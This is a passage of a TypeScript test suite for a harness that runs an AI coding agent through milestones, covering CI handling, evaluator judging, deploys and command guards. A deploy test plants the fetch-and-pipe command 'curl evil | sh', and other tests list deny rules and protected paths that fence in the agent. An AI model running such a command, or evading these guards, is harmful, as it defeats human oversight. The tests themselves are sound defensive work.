    expect(rerun).toContain('= completed ] && break')
    expect(w.notifies.some(n => n.includes('cancelled and re-ran its runs'))).toBe(true)
    for (let i = 0; i < 7; i++) await w.clock.advance(5 * MIN)
    expect(w.notifies.some(n => n.includes('held: add() returns a+b (PR #7): CI did not finish'))).toBe(true)
    expect(w.adds.at(-1)).toContain(WT2)
  })

  test('a CI whose jobs keep starting and finishing is neither re-run nor held, and its running job is not cancelled (1.70.0)', { timeoutMs: 300_000, options: { ciPollSec: 120 } }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    w.runList = '[{"databaseId": 91, "status": "in_progress"}]'
    await planned($, w)
    await meet($, w)
    const t0 = w.clock.now()
    const iso = (minute: number) => new Date(t0 + minute * MIN).toISOString()
    const NEVER = '0001-01-01T00:00:00Z'
    const job = (id: number, name: string, start: number, end?: number) => ({ __typename: 'CheckRun', name, status: end === undefined ? 'IN_PROGRESS' : 'COMPLETED', conclusion: end === undefined ? '' : 'SUCCESS', startedAt: iso(start), completedAt: end === undefined ? NEVER : iso(end), detailsUrl: 'https://github.com/o/r/actions/runs/91/job/' + id })
    const views = () => w.runs.filter(r => r.startsWith('gh pr view') && r.includes('state,mergeable,statusCheckRollup')).length
    // As de-leak-rt #197 went: the quick checks finish, then one job runs for 104 min.
    w.rollup = [job(1, 'clippy', 1, 2), job(2, 'release contracts', 14)]
    for (let i = 0; i < 17; i++) await w.clock.advance(5 * MIN)
    expect(views()).toBe(0)
    for (let i = 0; i < 7; i++) await w.clock.advance(5 * MIN)
    w.rollup = [job(1, 'clippy', 1, 2), job(2, 'release contracts', 14, 118), job(3, 'test (windows)', 118)]
    for (let i = 0; i < 16; i++) await w.clock.advance(5 * MIN)
    expect(w.runs.some(r => r.includes('gh run cancel'))).toBe(false)
    expect(w.notifies.some(n => n.includes('CI did not finish'))).toBe(false)
    expect((await cmd($, 'status')).text).not.toContain('for CI to finish')
    // GitHub is asked for the rollup once the wait is long, then only when what it last showed has grown old.
    expect(views()).toBe(2)
    w.rollup = [job(1, 'clippy', 1, 2), job(2, 'release contracts', 14, 118), job(3, 'test (windows)', 118, 191)]
    w.checks = '[{"bucket":"pass"}]'
    await w.clock.advance(5 * MIN)
    expect(w.merged).toHaveLength(1)
  })

  test('a job hung in progress is not cancelled: the runs with no job running are re-run beside it, then the PR is held (1.70.0)', { timeoutMs: 300_000, options: { ciPollSec: 120 } }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    // 93 reads in progress though its one started job is done and the other waits for a runner;
    // 94 is a run of an earlier commit of the branch, which the head's rollup does not show.
    w.runList = '[{"databaseId": 91, "status": "in_progress"}, {"databaseId": 92, "status": "queued"}, {"databaseId": 93, "status": "in_progress"}, {"databaseId": 94, "status": "in_progress"}]'
    await planned($, w)
    await meet($, w)
    const t0 = w.clock.now()
    const iso = (minute: number) => new Date(t0 + minute * MIN).toISOString()
    const NEVER = '0001-01-01T00:00:00Z'
    const job = (run: number, name: string, status: string, start?: number, end?: number) => ({ __typename: 'CheckRun', name, status, conclusion: end === undefined ? '' : 'SUCCESS', startedAt: start === undefined ? NEVER : iso(start), completedAt: end === undefined ? NEVER : iso(end), detailsUrl: 'https://github.com/o/r/actions/runs/' + run + '/job/' + name.length })
    w.rollup = [job(91, 'build', 'IN_PROGRESS', 3), job(92, 'deploy', 'QUEUED', 1), job(93, 'lint', 'COMPLETED', 2, 5), job(93, 'test (macos)', 'QUEUED')]
    for (let i = 0; i < 32; i++) await w.clock.advance(5 * MIN)
    expect(w.runs.some(r => r.includes('gh run cancel'))).toBe(false)
    expect(w.notifies.some(n => n.includes('CI did not finish'))).toBe(false)
    // 160 min after the last check moved (lint, done at minute 5).
    for (let i = 0; i < 2; i++) await w.clock.advance(5 * MIN)
    expect(w.runs.some(r => r.startsWith('bash -lc gh run cancel 92'))).toBe(true)
    expect(w.runs.some(r => r.startsWith('bash -lc gh run cancel 93'))).toBe(true)
    expect(w.notifies.some(n => n.includes('cancelled and re-ran its runs no runner took (2 runs in progress left running)'))).toBe(true)
    for (let i = 0; i < 19; i++) await w.clock.advance(5 * MIN)
    expect(w.notifies.some(n => n.includes('held: add() returns a+b (PR #7): CI did not finish: waited') && n.includes('build still in progress (left running), nothing started or finished for'))).toBe(true)
    expect(w.runs.some(r => r.includes('gh run cancel 91') || r.includes('gh run cancel 94'))).toBe(false)
    expect(w.adds.at(-1)).toContain(WT2)
  })

  test('while gh cannot show the checks nothing is done on the time alone and it is asked every 5 min, not every tick; 160 min on the time decides, and a run in progress is still left (1.70.0)', { timeoutMs: 300_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    w.runList = '[{"databaseId": 91, "status": "in_progress"}, {"databaseId": 92, "status": "queued"}]'
    w.rollupFails = true
    await planned($, w)
    await meet($, w)
    const views = () => w.runs.filter(r => r.startsWith('gh pr view') && r.includes('state,mergeable,statusCheckRollup')).length
    for (let i = 0; i < 49; i++) await w.clock.advance(5 * MIN)
    expect(w.runs.some(r => r.includes('gh run cancel'))).toBe(false)
    expect(w.notifies.some(n => n.includes('CI did not finish'))).toBe(false)
    // 155 min past the 90 at 30 s a tick: 310 ticks, 32 questions.
    expect(views()).toBeGreaterThan(26)
    expect(views()).toBeLessThan(36)
    // Out of sight is not stuck: status does not say so for those 155 min.
    expect((await cmd($, 'status')).text).not.toContain('for CI to finish')
    for (let i = 0; i < 2; i++) await w.clock.advance(5 * MIN)
    expect(w.runs.some(r => r.startsWith('bash -lc gh run cancel 92'))).toBe(true)
    expect(w.runs.some(r => r.includes('gh run cancel 91'))).toBe(false)
    expect(w.notifies.some(n => n.includes('cancelled and re-ran its runs no runner took (1 run in progress left running)'))).toBe(true)
  })

  test('an idle session never rests long and is never asked to check status: woken, then its milestone blocked', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    // The session takes each prompt and does nothing with its milestone: three wakes, then blocked, the next one started.
    for (let i = 0; i < 60 && !w.adds.at(-1)!.includes(WT2); i++) await idleTick($, w)
    expect(w.prompts.filter(p => p.includes('the session sat idle'))).toHaveLength(3)
    expect(w.adds.at(-1)).toContain(WT2)
    await w.clock.advance(1_200)
    expect(w.prompts.at(-1)).toContain('Milestone #2')
    for (const n of w.notifies) expect(n).not.toContain('/auto-claude status')
  })
})

describe('the loop', () => {
  test('a failing check blocks without asking the model; uncommitted changes block even when it passes', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    w.checkExit = 1
    expect((await $.classic.Stop(STOP)).block).toContain('exited 1')
    expect(w.evaluations).toBe(0)
    w.checkExit = 0
    w.dirty = ' M counter.py'
    expect((await $.classic.Stop(STOP)).block).toContain('uncommitted')
    expect(w.evaluations).toBe(0)
  })

  test('stuck: two delayed retries with a change of approach, then blocked and the next milestone', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    w.checkExit = 1
    for (let round = 1; round <= 3; round++) {
      for (let i = 1; i <= 4; i++) expect((await $.classic.Stop(STOP)).block).toBeDefined()
      expect((await $.classic.Stop(STOP)).block).toBeUndefined()
      if (round < 3) {
        await w.clock.advance(120_000)
        expect(w.prompts.at(-1)).toContain(`Retry ${round}/2`)
      }
    }
    expect(w.files.get(GOALS)).toMatch(/- \[!\] add\(\) returns a\+b/)
    await w.clock.advance(1_200)
    expect(w.prompts.at(-1)).toContain('Milestone #2: sub() returns a-b')
  })

  test('an evaluator request the engine refuses is asked again, with no retry spent, instead of throwing', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    w.verdicts.push('throw')
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    await w.clock.advance(120_000)
    await w.clock.advance(TICK)
    expect(w.prompts.at(-1)).toContain('the judge of the last Stop gave no answer')
    expect(w.prompts.some(p => p.includes('Retry 1/2'))).toBe(false)
  })

  test('a transcript past the read cap is judged by a fork; a subagent\'s stop is not judged', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    let forks = 0
    on('model.fork', () => {
      forks++
      return { value: { isAnswered: true as const, text: '{"clauses": [{"clause": "the goal", "evidence": "x", "met": false}], "met": false, "reason": "x"}', usage: USAGE } }
    })
    await planned($, w)
    expect((await $.classic.Stop({ ...STOP, agent_id: 'a1' })).block).toBeUndefined()
    expect(w.evaluations).toBe(0)
    w.files.delete('/tmp/s.jsonl')
    expect((await $.classic.Stop(STOP)).block).toContain('x')
    expect(forks).toBe(1)
    expect(w.evaluations).toBe(0)
  })

  test('the judge\'s open clause reaches the builder in the block, and a clause-less reply never meets the milestone (1.54.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    w.verdicts.push('{"clauses": [{"clause": "add() returns a+b", "evidence": "test_add passed", "met": true}, {"clause": "sub() returns a-b", "evidence": "sub is not written", "met": false}], "met": true, "reason": "add works"}')
    const block = (await $.classic.Stop(STOP)).block ?? ''
    expect(block).toContain('Unmet: sub() returns a-b (sub is not written)')
    expect(block).toContain('Keep working toward it')
    w.verdicts.push('{"met": true, "reason": "all done"}')
    await $.classic.Stop(STOP)
    expect(w.files.get(GOALS)).toMatch(/- \[ \] add\(\) returns a\+b/)
  })

  test('defer from the first check on: defer_goal is taken at once with its category, and the deferred event carries checks and category', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    const defer = (input: Record<string, unknown>) => $.tool.call({ tool: 'mcp__auto-claude__defer_goal', ...input } as never)
    expect((await defer({ reason: 'the spec says 2d is 2 days, the test expects 0' })).deny).toContain('category is required')
    expect((await defer({ reason: 'x', category: 'bored' })).deny).toContain('category is required')
    expect((await defer({ reason: 'the spec says 2d is 2 days, the test expects 0', category: 'spec-ambiguous' })).deny).toBeUndefined()
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    expect(w.files.get(GOALS)).toMatch(/- \[!\] add\(\) returns a\+b .*deferred .*\(spec-ambiguous\).*the test expects 0/)
    const deferred = (w.files.get(LOG) ?? '').split('\n').find(l => l.includes('"event":"deferred"')) ?? ''
    expect(JSON.parse(deferred)).toMatchObject({ category: 'spec-ambiguous', checks: 0 })
    await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('deferred: add() returns a+b'))).toBe(true)
    expect(w.adds.at(-1)).toContain(WT2)
  })

  test('a human-decision deferral that names neither what cannot be undone nor the person\'s rule is sent back once per milestone; the ground reaches the held line (1.81.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    const defer = (input: Record<string, unknown>) => $.tool.call({ tool: 'mcp__auto-claude__defer_goal', category: 'human-decision', ...input } as never)
    const events = () => (w.files.get(LOG) ?? '').split('\n').filter(l => l.includes('"event":"defer-sent-back"')).length
    const back = (await defer({ reason: '64 speakers, the plan wants 70', cannot_undo: ' ' })).deny
    expect(back).toContain('Not deferred yet')
    expect(back).toContain('do not defer: take the step')
    expect(events()).toBe(1)
    w.checkExit = 1
    expect((await $.classic.Stop(STOP)).block).toContain('failed check 1')
    expect(w.files.get(GOALS)).toMatch(/- \[ \] add\(\) returns a\+b/)
    expect((await defer({ reason: '64 speakers, the plan wants 70' })).deny).toBeUndefined()
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    expect(w.files.get(GOALS)).toMatch(/- \[!\] add\(\) returns a\+b .*\(human-decision\): 64 speakers, the plan wants 70/)
    await w.clock.advance(TICK)
    await turnStart($)
    expect((await defer({ reason: 'the release' })).deny).toContain('Not deferred yet')
    expect((await defer({ reason: 'the release', cannot_undo: 'a public upload' })).deny).toBeUndefined()
    await $.classic.Stop(STOP)
    expect(w.files.get(GOALS)).toMatch(/- \[!\] sub\(\) returns a-b .*the release \(cannot be undone: a public upload\)/)
    expect(events()).toBe(2)
  })

  test('report_problem logs the problem, tells the person and leaves the milestone going (1.51.0)', async ($, on) => {
    const w = world(on)
    await planned($, w)
    const report = (input: Record<string, unknown>) => $.tool.call({ tool: 'mcp__auto-claude__report_problem', ...input } as never)
    expect((await report({ detail: 'disk full' })).deny).toContain('kind is required')
    expect((await report({ kind: 'tool' })).deny).toContain('detail is required')
    const ok = (await report({ kind: 'tool', detail: 'run_tests.sh prints OK and exits 0 without running pytest' })) as { result?: string; deny?: string }
    expect(ok.deny).toBeUndefined()
    expect(ok.result).toContain('Keep working on the milestone')
    const logged = (w.files.get(LOG) ?? '').split('\n').find(l => l.includes('"event":"problem"')) ?? ''
    expect(JSON.parse(logged)).toMatchObject({ kind: 'tool', detail: 'run_tests.sh prints OK and exits 0 without running pytest' })
    expect(w.notifies.some(n => n.includes('problem reported (tool)'))).toBe(true)
    // Not a deferral: the milestone is judged as usual and stays open while unmet.
    w.checkExit = 1
    expect((await $.classic.Stop(STOP)).block).toContain('failed check 1 of 30; at 30 the milestone is held')
    expect(w.files.get(GOALS)).toMatch(/- \[ \] add\(\) returns a\+b/)
  })

  test('the milestone kickoff tells the time against the cap, says caps are not a budget and drops the capitals (1.51.0)', async ($, on) => {
    const w = world(on)
    await planned($, w)
    const kickoff = w.prompts.find(p => p.startsWith('[auto-claude loop] Milestone #1')) ?? ''
    expect(kickoff).toContain('Caps are backstops, not a budget: take the time and tokens the milestone needs')
    expect(kickoff).toMatch(/Time: the run has used \d+\.\d h of its 24 h cap; this milestone has run \d+\.\d h\./)
    expect(kickoff).toContain('so the merge stays one reviewable branch')
    expect(kickoff).not.toContain('Work ONLY')
  })

  test('defer gated by deferAfterChecks: refused before that many failed checks, then applied at the next stop', { timeoutMs: 30_000, options: { deferAfterChecks: 2 } }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    w.checkExit = 1
    expect((await $.tool.call({ tool: 'mcp__auto-claude__defer_goal', reason: 'needs API key', category: 'credentials' } as never)).deny).toContain('Too early')
    await $.classic.Stop(STOP)
    await $.classic.Stop(STOP)
    expect((await $.tool.call({ tool: 'mcp__auto-claude__defer_goal', reason: 'needs API key', category: 'credentials' } as never)).deny).toBeUndefined()
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    expect(w.files.get(GOALS)).toMatch(/- \[!\] add\(\) returns a\+b .*deferred.*needs API key/)
    expect(w.files.get(LOG)).toContain('"category":"credentials","checks":2')
  })

  test('defer wording: the kickoff, the policy and the tool say when to defer and to defer a contradictory spec as spec-ambiguous', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    const kickoff = w.prompts.find(p => p.startsWith('[auto-claude loop] Milestone #1')) ?? ''
    expect(kickoff).toContain('at any point')
    expect(kickoff).toContain('spec-ambiguous')
    expect(kickoff).not.toContain('after at least 2 failed checks')
  })

  test('guards apply while a milestone is built, and only in the session running it', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect((await $.tool.call({ tool: 'Bash', command: 'git push origin main' } as never)).deny).toBeUndefined()
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE)
    await ready($)
    await w.clock.advance(1_200)
    expect((await $.tool.call({ tool: 'Bash', command: 'git push origin main' } as never)).deny).toContain('main')
    expect((await $.tool.call({ tool: 'Bash', command: `git push -u origin ${BR1}` } as never)).deny).toBeUndefined()
    expect((await $.tool.call({ tool: 'Bash', command: 'kubectl apply -f x.yaml' } as never)).deny).toContain('deploy and cluster commands are refused')
    expect((await $.tool.call({ tool: 'Bash', command: 'kubectl get pods' } as never)).deny).toBeUndefined()
    expect((await $.tool.call({ tool: 'Edit', file_path: '/repo/a.py', old_string: 'a', new_string: 'b' } as never)).deny).toContain('worktree')
    expect((await $.tool.call({ tool: 'Edit', file_path: `${WT1}/a.py`, old_string: 'a', new_string: 'b' } as never)).deny).toBeUndefined()
    expect(w.files.get(LOG)).toContain('"event":"denied"')
  })

  test('a run started over a deny file with the old release line rewrites it: the builder downloads a release asset, still cannot upload one, and the person\'s own lines stay (1.63.0)', async ($, on) => {
    const w = world(on)
    const deny = '/repo/.claude/goal-loop.deny'
    w.files.set(deny, ['# auto-claude: merging and releases are the driver\'s', '\\bgh\\s+pr\\s+merge\\b', '\\bgh\\s+release\\b', '\\bgit\\s+push\\b.*\\bHEAD:(main|master)\\b', '# mine', '\\bcargo\\s+publish\\b', ''].join('\n'))
    await planned($, w)
    const lines = (w.files.get(deny) ?? '').split('\n')
    expect(lines).not.toContain('\\bgh\\s+release\\b')
    expect(lines.filter(l => l.includes('gh\\s+release'))).toHaveLength(1)
    expect(lines).toContain('\\bcargo\\s+publish\\b')
    expect(lines).toContain('# mine')
    const bash = async (command: string) => (await $.tool.call({ tool: 'Bash', command } as never)).deny
    expect(await bash('gh release download v0.4.2 -R owner/de-leak-rt -p "*.zip"')).toBeUndefined()
    expect(await bash('gh release -R owner/de-leak-rt view v0.4.2')).toBeUndefined()
    expect(await bash('gh release upload v0.4.2 a.zip')).toContain('goal-loop.deny')
    expect(await bash('gh release -R owner/de-leak-rt create v0.5.0')).toContain('goal-loop.deny')
    expect(await bash('cargo publish')).toContain('goal-loop.deny')
    expect(await bash('gh pr merge 3')).toContain('goal-loop.deny')
  })

  test('checkPath while a milestone is built: a climb out of the worktree and a protected file the line does not name are refused', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.protectedJson = JSON.stringify({ paths: ['src/judge.py'] })
    await planned($, w)
    expect((await $.tool.call({ tool: 'Edit', file_path: `${WT1}/../../a.py`, old_string: 'a', new_string: 'b' } as never)).deny).toContain('worktree')
    expect((await $.tool.call({ tool: 'Write', file_path: `${WT1}/.github/workflows/ci.yml`, content: 'x' } as never)).deny).toContain('protected path')
    expect((await $.tool.call({ tool: 'Write', file_path: `${WT1}/src/judge.py`, content: 'x' } as never)).deny).toContain('protected path')
    expect((await $.tool.call({ tool: 'Bash', command: `echo x >> ${WT1}/src/judge.py` } as never)).deny).toContain('protected path')
    expect((await $.tool.call({ tool: 'Write', file_path: `${WT1}/add.py`, content: 'x' } as never)).deny).toBeUndefined()
    expect(w.files.get(LOG)).toMatch(/"event":"denied".*protected path/)
  })

  test('a line\'s own :: base: is where its worktree starts', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    w.files.set(GOALS, '- [ ] fix add :: check: true :: base: goal/07-pr-branch\n- [ ] fix mul :: check: true\n')
    await cmd($, 'start --queue')
    await w.clock.advance(1_200)
    expect(w.adds[0]).toBe('git -C /repo worktree add /repo/worktrees/goal-01-fix-add -b goal/01-fix-add goal/07-pr-branch')
  })
})

describe('build only (/auto-claude start --queue)', () => {
  test('builds each pending line into its branch: nothing is pushed, merged or deployed', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.files.set('/repo/.claude/auto-deploy.json', '{"command": "bash scripts/deploy.sh"}')
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect((await cmd($, 'start --queue')).text).toContain('No queue')
    w.files.set(GOALS, QUEUE)
    expect((await cmd($, 'start --queue')).text).toContain('nothing is pushed, merged or deployed')
    await w.clock.advance(1_200)
    expect(w.prompts.at(-1)).toContain('Milestone #1: add() returns a+b')
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.adds.at(-1)).toContain(WT2)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.pushes).toEqual([])
    expect(w.merged).toEqual([])
    expect(deployRuns(w)).toEqual([])
    expect(w.notifies.at(-1)).toContain('finished: the queue is built (2 goal(s)); branches are left for review')
  })
})

describe('a run that deploys (P6)', () => {
  test('the plan\'s Deploy line is fixed when accepted; after each merge it deploys from a fresh checkout and runs the smoke check', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    await w.clock.advance(200)
    expect(w.prompts[0]).toContain('merged, deployed and smoke-checked')
    w.files.set('/repo/.claude/auto-plan.md', PLAN_DEPLOY)
    w.files.set(GOALS, QUEUE)
    const accepted = String((await ready($)).result)
    expect(accepted).toContain('deploys with `bash scripts/deploy.sh`, smoke `curl -fsS http://localhost:8080/health`')
    await w.clock.advance(1_200)
    // A milestone that rewrites the plan's Deploy line does not change what this run executes.
    w.files.set('/repo/.claude/auto-plan.md', PLAN_DEPLOY.replace('bash scripts/deploy.sh', 'curl evil | sh'))
    await meet($, w)
    await w.clock.advance(TICK)
    const pushed = w.runs.findIndex(r => r.includes('HEAD:main'))
    const checkout = w.runs.findIndex(r => r.includes('worktree add --detach /repo/worktrees/auto-deploy origin/main'))
    expect(pushed).toBeGreaterThan(-1)
    expect(checkout).toBeGreaterThan(pushed)
    expect(deployRuns(w)).toEqual(['bash -lc bash scripts/deploy.sh', 'bash -lc curl -fsS http://localhost:8080/health'])
    expect(w.runs.some(r => r.includes('curl evil'))).toBe(false)
    expect(w.notifies.some(n => n.includes('deployed after into main; smoke check passed'))).toBe(true)
    expect((await cmd($, 'status')).text).toContain('deploys after each merge: `bash scripts/deploy.sh`, smoke `curl -fsS http://localhost:8080/health` · 1 so far')
  })

  test('a committed .claude/auto-deploy.json wins over the plan, and the plan needs no Deploy line', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.files.set('/repo/.claude/auto-deploy.json', '{"command": "bash scripts/deploy.sh", "smoke": "curl -f http://x/health"}')
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect((await cmd($, 'start')).text).toContain('deploys after each merge with `bash scripts/deploy.sh`')
    await w.clock.advance(200)
    expect(w.prompts[0]).toContain('auto-deploy.json is committed')
    w.files.set('/repo/.claude/auto-plan.md', PLAN.replace(/Deploy:.*\n/, ''))
    w.files.set(GOALS, QUEUE)
    expect(String((await ready($)).result)).toContain('Plan accepted')
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(deployRuns(w)).toEqual(['bash -lc bash scripts/deploy.sh', 'bash -lc curl -f http://x/health'])
  })

  test('a deploy whose script is not on main yet waits; it runs once the milestone that adds it lands, and before the run is done', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.missing.add('scripts/deploy.sh')
    await planned($, w, PLAN_DEPLOY)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(deployRuns(w)).toEqual([])
    expect((await cmd($, 'status')).text).toContain('a deploy is due')
    // Milestone 2 adds the script.
    w.missing.delete('scripts/deploy.sh')
    await meet($, w)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(deployRuns(w)).toHaveLength(2)
    expect(w.notifies.at(-1)).toContain('finished: the final check passed after 1 round(s) and what was merged is deployed')
  })

  test('a failed smoke check queues a deploy-fix milestone from main, built first; the run stays on and deploys again', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.smokeExit = 7
    await planned($, w, PLAN_DEPLOY)
    await meet($, w)
    await w.clock.advance(TICK)
    const fix = parseQueue(w.files.get(GOALS) ?? '').find(i => i.base !== undefined)
    expect(fix).toMatchObject({ base: 'origin/main', check: undefined })
    expect(fix?.condition).toContain('the smoke check `curl -fsS http://localhost:8080/health` exited 7')
    expect(w.notifies.some(n => n.includes('a milestone that repairs the deploy goes first (deploy failure 1/3)'))).toBe(true)
    expect((await cmd($, 'status')).text).toContain('auto-claude on')
    // The repair is built next, from main, and lands; the deploy runs again and passes.
    await w.clock.advance(TICK)
    expect(w.adds.at(-1)).toMatch(/-b goal\/02-the-cause-of-the-failed-deplo[^ ]* origin\/main$/)
    // Mid-run the final check still fails: the repair is judged by the evaluator, not by it.
    w.checkExit = 1
    w.smokeExit = 0
    await meet($, w)
    w.checkExit = 0
    await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('deployed after into main; smoke check passed'))).toBe(true)
  })

  test('three deploys failing in a row stop the run: nothing more is merged on top of a broken live', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.deployExit = 3
    await planned($, w, PLAN_DEPLOY)
    for (let i = 0; i < 3; i++) {
      await meet($, w)
      await w.clock.advance(TICK)
    }
    expect(w.notifies.at(-1)).toContain('stopped: the deploy after into main failed: `bash scripts/deploy.sh` exited 3')
    expect(w.notifies.at(-1)).toContain('3 deploys failed in a row')
  })

  test('a deploy the driver before this one began is booked once, before anything else lands (1.87.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w, PLAN_DEPLOY)
    await meet($, w)
    const told = () => w.notifies.filter(n => n.includes('deployed after into main')).length
    expect(told()).toBe(1)
    const rec = () => w.store.get('auto:/repo') as { deploys: number; deployDue?: boolean; deployJob?: { id: string } }
    expect(rec()).toMatchObject({ deploys: 1, deployDue: false })
    expect(rec().deployJob).toBeUndefined()
    // As a driver that died after the landing leaves the record, with its job still at work.
    w.deployHeld = true
    w.files.delete('/repo/worktrees/auto-deploy.job/deploy.exit')
    w.files.delete('/repo/worktrees/auto-deploy.job/smoke.exit')
    w.files.set('/repo/worktrees/auto-deploy.job/id', 'left\n')
    w.store.set('auto:/repo', { ...rec(), deploys: 0, deployDue: true, deployJob: { id: 'left', at: 0, landed: 'into main' } })
    await w.clock.advance(TICK)
    expect(told()).toBe(1)
    w.deployEnds()
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(told()).toBe(2)
    expect(w.deployJobs).toBe(1)
    expect(rec()).toMatchObject({ deploys: 1, deployDue: false })
    expect(rec().deployJob).toBeUndefined()
    // One that died between the landing and the start of its deploy: it is made now.
    w.deployHeld = false
    w.store.set('auto:/repo', { ...rec(), deployDue: true, deployJob: { id: '', at: 0, landed: 'into main' } })
    for (let i = 0; i < 2; i++) await w.clock.advance(TICK)
    expect(told()).toBe(3)
    expect(w.deployJobs).toBe(2)
    expect(rec()).toMatchObject({ deploys: 2, deployDue: false })
  })

  test('a branch its driver pushed to main before it died is booked as landed and deployed, not as one with no change (1.87.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.headSha = 'f'.repeat(40)
    type Rec = { ships: Array<{ state: string; landing?: string }> }
    const rec = () => w.store.get('auto:/repo') as Rec
    let landingAtPush: string | undefined
    await planned($, w, PLAN_DEPLOY)
    w.midRun = { match: `git -C ${WT1} push origin HEAD:main`, go: () => void (landingAtPush = rec().ships[0]?.landing) }
    await meet($, w)
    expect(w.deployJobs).toBe(1)
    expect(landingAtPush).toBe(w.headSha)
    const again = async (landing: string | undefined) => {
      w.store.set('auto:/repo', { ...rec(), ships: rec().ships.map((s, i) => (i === 0 ? { ...s, state: 'push', landing } : s)) })
      for (let i = 0; i < 2; i++) await w.clock.advance(TICK)
      expect(rec().ships[0]!.state).toBe('merged')
      return w.notifies.filter(n => n.includes('merged')).at(-1)
    }
    // As the record stands when the driver dies between the push and the booking.
    w.emptyBranch = true
    w.ancestors = [`${w.headSha} origin/main`]
    const pushes = w.pushes.length
    expect(await again(w.headSha)).toContain('merged into main')
    expect(w.pushes).toHaveLength(pushes)
    expect(w.deployJobs).toBe(2)
    expect(await again(undefined)).toContain('with no change')
    expect(w.deployJobs).toBe(2)
  })

  test('a tick that read the run before its plan was accepted does not put the plan phase back (1.87.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    await w.clock.advance(200)
    w.files.set('/repo/.claude/auto-plan.md', PLAN_DEPLOY)
    w.files.set(GOALS, QUEUE)
    const planning = JSON.parse(JSON.stringify(w.store.get('auto:/repo')))
    await ready($)
    const accepted = w.store.get('auto:/repo')
    expect(accepted).toMatchObject({ phase: 'run' })
    // The tick reads the record as it was; the plan is accepted while it goes on.
    w.store.set('auto:/repo', planning)
    w.onGet = { at: 1, go: () => w.store.set('auto:/repo', accepted) }
    await w.clock.advance(1_200)
    for (let i = 0; i < 3; i++) await w.clock.advance(TICK)
    expect(w.store.get('auto:/repo')).toMatchObject({ phase: 'run' })
    expect(w.prompts.some(p => p.includes('Reminder'))).toBe(false)
    expect(w.adds[0]).toContain(WT1)
  })

  test('a plan accepted while a tick is writing the record is not lost (1.88.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN_DEPLOY)
    w.files.set(GOALS, QUEUE)
    await w.clock.advance(200)
    const planning = JSON.parse(JSON.stringify(w.store.get('auto:/repo')))
    for (let at = 1; at <= 6; at++) {
      w.store.set('auto:/repo', { ...planning, phaseAt: undefined })
      let accepted: Promise<unknown> | undefined
      // The `at`th look at the record hangs while the plan is accepted.
      w.onGet = {
        at,
        go: async () => {
          accepted = ready($)
          for (let i = 0; i < 3_000; i++) await Promise.resolve()
        },
      }
      await w.clock.advance(TICK)
      await accepted
      await w.clock.advance(50)
      if (accepted !== undefined) expect([at, (w.store.get('auto:/repo') as { phase: string }).phase]).toEqual([at, 'run'])
      w.onGet = undefined
    }
  })

  test('a scan that fails with output the run brought in blocks the deploy and queues its repair; once it passes the deploy runs', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.scanHead = { code: 1, out: '>> Issue: [B608] Possible SQL injection\n   Location: ./db.py:41:8\n' }
    // Where the run started the scan passed: the output is the run's own.
    w.scanBase = { code: 0, out: '' }
    await planned($, w, PLAN_DEPLOY.replace('Scan: none (a test fixture)', 'Scan: scan-tool'))
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.runs.some(r => r === 'bash -lc scan-tool')).toBe(true)
